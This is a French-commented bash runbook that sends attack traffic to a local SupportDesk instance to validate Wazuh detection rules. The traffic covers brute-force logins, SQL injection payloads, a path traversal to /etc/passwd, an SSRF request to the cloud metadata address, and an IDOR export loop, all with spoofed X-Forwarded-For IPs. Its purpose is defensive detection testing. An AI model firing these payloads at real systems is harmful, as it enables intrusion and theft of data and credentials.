#!/usr/bin/env bash
# =============================================================================
#  SupportDesk - Script de démonstration d'attaques (runbook)
#  Cible : http://localhost:3000 (instance locale dockerisée UNIQUEMENT)
#  But   : générer du trafic malveillant pour valider les règles Wazuh 100101-100109
#
#  Règles d'engagement : attaques limitées à l'instance locale. Aucune cible tierce.
#  L'IP source est injectée via l'en-tête X-Forwarded-For (l'app la lit de là).
# =============================================================================
set -u
BASE="http://localhost:3000"
COOKIE_USER="$(mktemp)"
COOKIE_ADMIN="$(mktemp)"

echo "==================================================================="
echo " SupportDesk - Lancement des attaques de démonstration"
echo "==================================================================="

# --- Pré-requis : ouvrir des sessions authentifiées -------------------------
echo "[*] Connexion en tant qu'utilisateur (jdupont)..."
curl -s -o /dev/null -c "$COOKIE_USER" -X POST "$BASE/login" \
  --data "email=jdupont@supportdesk.local&password=User_123"

echo "[*] Connexion en tant qu'admin..."
curl -s -o /dev/null -c "$COOKIE_ADMIN" -X POST "$BASE/login" \
  --data "email=admin@supportdesk.local&password=Admin_123"

# --- 1. BRUTE FORCE (règle 100102) ------------------------------------------
#  6 échecs de connexion depuis la même IP => doit déclencher 100102 (niveau 10)
echo ""
echo "[1] Brute force : 6 échecs de login depuis 198.51.100.7"
for i in $(seq 1 6); do
  curl -s -o /dev/null -X POST "$BASE/login" \
    -H "X-Forwarded-For: 198.51.100.7" \
    --data "email=admin@supportdesk.local&password=wrong$i"
done

# --- 2. INJECTION SQL (règle 100103) ----------------------------------------
echo "[2] Injection SQL sur /tickets/search depuis 203.0.113.66"
curl -s -o /dev/null -b "$COOKIE_USER" -X POST "$BASE/tickets/search" \
  -H "X-Forwarded-For: 203.0.113.66" \
  --data "search=x' OR '1'='1"

# --- 3. PATH TRAVERSAL (règle 100104) ---------------------------------------
echo "[3] Path traversal sur /kb/view depuis 203.0.113.70"
curl -s -o /dev/null -b "$COOKIE_USER" \
  -H "X-Forwarded-For: 203.0.113.70" \
  "$BASE/kb/view?doc=../../../../../../etc/passwd"

# --- 4. SSRF (règle 100105) -------------------------------------------------
echo "[4] SSRF sur /admin/fetch (métadonnées cloud) depuis 203.0.113.90"
curl -s -o /dev/null -b "$COOKIE_ADMIN" -X POST "$BASE/admin/fetch" \
  -H "X-Forwarded-For: 203.0.113.90" \
  --data "url=http://169.254.169.254/latest/meta-data/"

# --- 5. EXFILTRATION / IDOR (règle 100107) ----------------------------------
#  8 exports de tickets de DIFFÉRENTS propriétaires depuis la même IP
echo "[5] Exfiltration : export de 8 tickets depuis 203.0.113.80"
for id in $(seq 1 8); do
  curl -s -o /dev/null -b "$COOKIE_USER" \
    -H "X-Forwarded-For: 203.0.113.80" \
    "$BASE/tickets/$id/export"
done

# --- 6. ERREUR SERVEUR / SQLi à impact (règle 100109) -----------------------
echo "[6] SQLi à impact (UNION cassé -> 500) depuis 203.0.113.66"
curl -s -o /dev/null -b "$COOKIE_USER" -X POST "$BASE/tickets/search" \
  -H "X-Forwarded-For: 203.0.113.66" \
  --data "search=x' UNION SELECT 1,2,3,4,5,6,7,8,9--"

rm -f "$COOKIE_USER" "$COOKIE_ADMIN"
echo ""
echo "==================================================================="
echo " Terminé. Vérifie les alertes dans le dashboard (rule.id:1001*)"
echo "==================================================================="
